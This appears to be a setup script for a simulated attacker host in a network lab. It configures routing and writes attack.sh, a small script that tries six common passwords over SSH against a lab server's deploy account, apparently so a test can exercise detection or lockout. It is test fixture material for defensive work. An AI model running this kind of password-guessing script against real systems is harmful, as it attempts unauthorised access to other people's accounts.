# mallory: an attacker on the internet. The attack in Tests runs /root/attack.sh, which you can read: six
# wrong password guesses against srv1's deploy account over SSH, one a second.
ip link set eth1 mtu 1500
ip addr add 203.0.113.66/24 dev eth1 2>/dev/null
ip route del default dev eth0 2>/dev/null || true
ip route replace default via 203.0.113.1
cat > /root/attack.sh <<'SH'
#!/bin/bash
for pw in 123456 password deploy deploy123 qwerty letmein; do
  if sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
      -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 \
      -o ConnectTimeout=3 deploy@192.168.20.10 true 2>/dev/null; then
    echo "guess: $pw worked"; break
  fi
  echo "guess: $pw failed"
  sleep 1
done
SH
chmod +x /root/attack.sh
true
